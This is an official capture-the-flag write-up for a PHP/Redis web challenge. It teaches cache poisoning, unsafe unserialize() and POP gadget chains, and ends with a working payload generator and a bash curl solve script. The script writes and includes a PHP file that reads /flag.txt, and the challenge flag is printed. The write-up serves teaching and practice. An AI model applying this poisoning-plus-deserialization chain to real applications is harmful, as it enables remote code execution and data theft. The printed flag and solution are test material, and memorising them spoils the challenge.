# sloth core — Official Writeup

## Challenge Information

- **Category:** Web
- **Difficulty:** Hard
- **Primary concepts:** cache poisoning, PHP deserialization, POP chains, black-box enumeration
- **Environment:** PHP + Apache + Redis

---

## Description:

> The laundromat shut down three months ago. Since then, laundry has become a nightmare.
> The chair is the new system now, typical sloth behavior.
> Somewhere in the pile, old habits remain buried.

---

## Flag
ACM{n0t_a_m3ss_just_0pt1m1z3d_c4ch3}

---

## Overview

This challenge was designed to make players combine two bugs that are each common in real systems:

1. **A cache poisoning primitive**
2. **An unsafe PHP deserialization sink**

The intended exploit path is:

```text
/lookbook/refresh  -> poison a Redis-backed render cache entry
/chair?event=...   -> force the application to read the poisoned entry
base64 decode      -> recover a serialized PHP object
unserialize()      -> instantiate attacker-controlled objects
__destruct() chain -> write PHP to /tmp and include it
```

At a high level, the bug is not “a direct RCE endpoint.”
Instead, it is:
* one route lets the attacker place arbitrary data into a shared cache
* another route trusts and deserializes that cached data
* the application contains a chain of classes whose destructor-side effects become exploitable


# 1. Black-box discovery process

This challenge was not meant to be solved by reading source code.
Players only interacted with a live application.

The visible public routes looked normal:

* `/`
* `/chair/daily-grind`
* `/chair/interview`
* `/chair/after-hours`

From there, the intended discovery process was:

1. browse the site
2. inspect responses carefully
3. notice hints in headers and `robots.txt`
4. discover `/lookbook/refresh`
5. test whether it influences public content
6. realize it is populating the same cache later consumed by `/chair`

That black-box reasoning is important. A strong web solver does not only fuzz for obvious endpoints. They also:

* inspect headers
* inspect route naming patterns
* inspect robots files
* compare repeated requests
* look for state transitions
* check whether one endpoint influences another
---

# 2. Cache poisoning, explained thoroughly

## 2.1 What caching is

A cache stores a previously computed result so the application can reuse it later without recalculating it.

For example:

* rendering a page
* fetching an expensive API response
* storing a compiled template
* storing a serialized object representation

Instead of recomputing every request, the server might do:

```text
request -> compute response -> store in Redis -> reuse on later requests
```
---

## 2.2 What cache poisoning is

**Cache poisoning** means the attacker causes a cache to store malicious or unintended content, which is then served or consumed later in a more trusted context.

In many CTFs, cache poisoning is shown as “store XSS in a cache, get XSS later.”
But in real systems, cache poisoning can be much broader:

* poisoned HTML
* poisoned JSON
* poisoned fragments
* poisoned internal metadata
* poisoned serialized objects

---

## 2.3 Why the cache was poisonable here

The route `/lookbook/refresh` accepted attacker-controlled `snapshot` data and stored it in Redis.

The public route: `/chair?event=interview` later read from the same render cache.
So the attacker could do this:
```text
send attacker-controlled snapshot to refresh endpoint
        ↓
Redis stores it under the render key for interview
        ↓
public chair endpoint loads that same Redis entry
```
That is the core cache poisoning primitive.

---

## 2.4 Why the key matters

The application did not store all views under one global cache key.
The key depended on request context such as:

* the host
* the requested view / normalized route
* the palette context

This matters because real cache poisoning often fails unless the attacker matches the exact cache key derivation.

That is an important lesson:
**cache poisoning is usually not just “write anywhere.” It is “write the exact thing later read by the victim code path.”**

So the exploit must align:

* the same host
* the same palette / cookie context
* the same event or route
* the same canonicalized form of that route

In this challenge, the simplest working path was to keep everything at default values and poison the `interview` view, then trigger the same view.

---

# 3. PHP deserialization, explained thoroughly

## 3.1 Serialization

Serialization converts an in-memory structure into a storable format.

For example, an object like:

```php
$user = new User("alice");
```

might be converted into a string representation so it can be:

* saved in Redis
* saved in a file
* transmitted over the network
* reused later

PHP’s native serialization format can store objects, arrays, strings, numbers, and more.

---

## 3.2 Unserialization

`unserialize()` reverses that process. It takes the serialized string and reconstructs the original value.

This is convenient, but also dangerous, because reconstructing an object is not a passive operation in PHP. It can trigger application behavior through:

* magic methods
* destructors
* wakeup logic
* type-sensitive side effects
* later method calls on restored objects

That is why deserialization bugs can become severe very quickly.

---

## 3.3 Why PHP deserialization bugs are powerful

PHP objects are not just bags of data. They are instances of classes with behavior.

So when an attacker controls the serialized payload, they can often choose:

* which class gets instantiated
* which properties get assigned
* which nested objects are linked together

That means the attacker can build a small object graph that, once restored, causes the application to execute its own logic in an unintended way.

This is not “injecting code” in the classic sense.
It is more like:

> “Force the application to instantiate a set of legitimate classes whose normal methods combine into dangerous behavior.”

That is the essence of PHP object injection.

---

## 3.4 Why the sink in this challenge is unsafe

The application retrieved cached data and then did the equivalent of:

```php
$payload = base64_decode($snapshot);
$value = unserialize($payload, ['allowed_classes' => true]);
```

That is unsafe because:

* the attacker controls the cached blob
* the attacker controls the serialized content
* class instantiation is allowed
* the application contains classes with dangerous destructor-side effects

At that point, exploitation becomes a matter of finding the right gadget chain.

---

# 4. POP chains, explained thoroughly

## 4.1 What a POP chain is

A **POP chain** is a sequence of class behaviors that an attacker can trigger by controlling object state.

POP stands for **Property-Oriented Programming**.

The name is inspired by ROP, but the idea is different:

* in ROP, the attacker chains machine-level code gadgets
* in POP, the attacker chains object properties and methods in application code

The attacker does not need to inject their own new class.
They only need to use classes already present in the application.

---

## 4.2 What makes a good gadget

A useful gadget often has one of these features:

* a magic method such as `__destruct()`, `__wakeup()`, `__toString()`
* a method that writes files
* a method that includes files
* a method that invokes callbacks
* a method that forwards attacker-controlled data into a sink

The most dangerous applications are not those with one clearly malicious class.
They are those with many innocent-looking classes that become dangerous when connected in the wrong way.

That is exactly what this challenge used.

---

## 4.3 The working chain in this challenge

The intended gadgets were:

* `DeferredFrame`
* `FrameQueue`
* `TemplateStore`

Conceptually:

### `DeferredFrame`

Its destructor checks whether it is active, then calls `flush()` on its internal queue object.

### `FrameQueue`

Its `flush()` method iterates over items and forwards them to a store object.

### `TemplateStore`

Its `publish()` method writes data to a file in `/tmp`.
If the filename ends with `.php`, it includes that file.

This means the attacker can cause:

```text
destructor
  -> queue flush
  -> publish item
  -> write PHP file
  -> include PHP file
```

That is the execution path.

---

# 5. Why destructors matter

## 5.1 What `__destruct()` does

In PHP, `__destruct()` runs automatically when an object is destroyed, usually at the end of the request or when the last reference disappears.

That makes destructors interesting in exploitation because they are often:

* automatic
* forgotten by developers
* not associated with user-controlled input
* treated as cleanup logic rather than attacker-facing logic

---

## 5.2 Why destructors are dangerous here

The application did not need to explicitly call the attacker-controlled object.

Even if the restored object was never rendered, the exploit could still succeed because:

* the object existed after `unserialize()`
* PHP kept it alive until shutdown
* shutdown triggered `__destruct()`
* `__destruct()` started the chain

This is an important concept:
**deserialization exploitation often happens after the application seems “done” with the object.**

That is why the page could display only a generic banner while still being exploitable.

---

# 6. The decoy gadget and why it exists

The challenge included a decoy class, `TraceNote`, that looked attractive because it also did work in `__destruct()`.
This was intentional.

A common weakness in solving deserialization challenges is stopping at the first class that “looks dangerous.”
That is not enough. A proper solve requires asking:

* can I control its relevant properties?
* does it produce the primitive I need?
* is it reachable through deserialization?
* does it yield the real flag path?
* is it just bait?

In this challenge, abusing `TraceNote` returned a fake flag.

This served two purposes:

1. reward careful chain analysis
2. punish shallow “grep for destructor, hope for win” reasoning
---

# 7. Building the exploit

## 7.1 The target behavior

We want a chain that ultimately executes:

```php
<?php echo file_get_contents('/flag.txt'); ?>
```

The application already contains a gadget that can write a file and include it.
So we do not need a direct command execution sink.

That is a useful lesson:
**code execution is not only `system()` or `exec()`. File write plus include is enough.**

---

## 7.2 The object graph

The working payload used these property values:

* `DeferredFrame::$active = true`
* `DeferredFrame::$buffer = FrameQueue`
* `FrameQueue::$store = TemplateStore`
* `FrameQueue::$items = [""]`
* `TemplateStore::$target = "pwn.php"`
* `TemplateStore::$prefix = "<?php echo file_get_contents('/flag.txt'); ?>"`

Why this is enough:

* the queue flushes one empty string item
* `publish("")` writes `prefix . ""`
* the file ends up containing the PHP payload
* the target name ends in `.php`
* the file is included automatically

So the entire exploit is just:
**use the application’s own logic to write and include a PHP fragment.**

---

## 7.3 Why the payload is base64-encoded

The refresh route accepted a text `snapshot`.
Base64 was used so the serialized payload could be transported cleanly through HTTP without worrying about quoting or parser edge cases.

This is common in real exploits too:

* binary blobs
* serialized objects
* compressed data
* signed-looking tokens

Base64 is often just a transport layer convenience, not a security control.

---

# 8. Reliable trigger path

One interesting detail from testing was that the most reliable trigger was `/chair?event=interview` rather than the pretty route form.

This is another good lesson:

> In cache/keyed systems, “close enough” is not enough.

A payload can be perfect and still fail if the request path does not resolve to the same cache key.

---

# 9. Exploit script

## 9.1 Payload generator

```bash
php -r '
class DeferredFrame { public bool $active = true; public mixed $buffer; }
class FrameQueue { public mixed $store; public array $items = [""]; }
class TemplateStore { public string $target = "pwn.php"; public string $prefix = "<?php echo file_get_contents(\"/flag.txt\"); ?>"; }

$f = new DeferredFrame();
$q = new FrameQueue();
$t = new TemplateStore();

$q->store = $t;
$f->buffer = $q;

echo base64_encode(serialize($f)), PHP_EOL;
'
```

---

## 9.2 Full solve script

```bash
#!/usr/bin/env bash
set -euo pipefail

BASE="${1:-http://localhost:8080}"
JAR="$(mktemp)"

PAYLOAD="$(php -r '
class DeferredFrame { public bool $active = true; public mixed $buffer; }
class FrameQueue { public mixed $store; public array $items = [""]; }
class TemplateStore { public string $target = "pwn.php"; public string $prefix = "<?php echo file_get_contents(\"/flag.txt\"); ?>"; }

$f = new DeferredFrame();
$q = new FrameQueue();
$t = new TemplateStore();

$q->store = $t;
$f->buffer = $q;

echo base64_encode(serialize($f));
')"

echo "[*] Poisoning cache"
curl -sG "$BASE/lookbook/refresh" \
  -c "$JAR" -b "$JAR" \
  --data-urlencode 'view=interview' \
  --data-urlencode "snapshot=$PAYLOAD"
echo

echo "[*] Triggering sink"
curl -s "$BASE/chair?event=interview" \
  -c "$JAR" -b "$JAR"
echo
```

---

# 10. Interpreting intermediate output

A very useful intermediate signal during solving was the page showing:

```html
<article class="banner"><h2>Look restored</h2><p>Background frame selected.</p></article>
```

That output tells us several things:

* the poisoned cache entry was read
* the cache key alignment was correct
* the snapshot survived transport
* `unserialize()` returned an object-like value
* the application recognized it as a non-renderable restored structure

# 11. Final exploit path

```text id="xg1xzr"
/lookbook/refresh?view=interview&snapshot=<base64(serialized DeferredFrame chain)>
        ↓
Redis render cache entry for the interview view is poisoned
        ↓
GET /chair?event=interview
        ↓
application reads the poisoned cache entry
        ↓
snapshot is base64-decoded
        ↓
PHP unserialize() restores attacker-controlled objects
        ↓
request shutdown occurs
        ↓
DeferredFrame::__destruct()
        ↓
FrameQueue::flush()
        ↓
TemplateStore::publish("")
        ↓
write PHP file into /tmp
        ↓
include the written PHP file
        ↓
echo file_get_contents('/flag.txt')
```
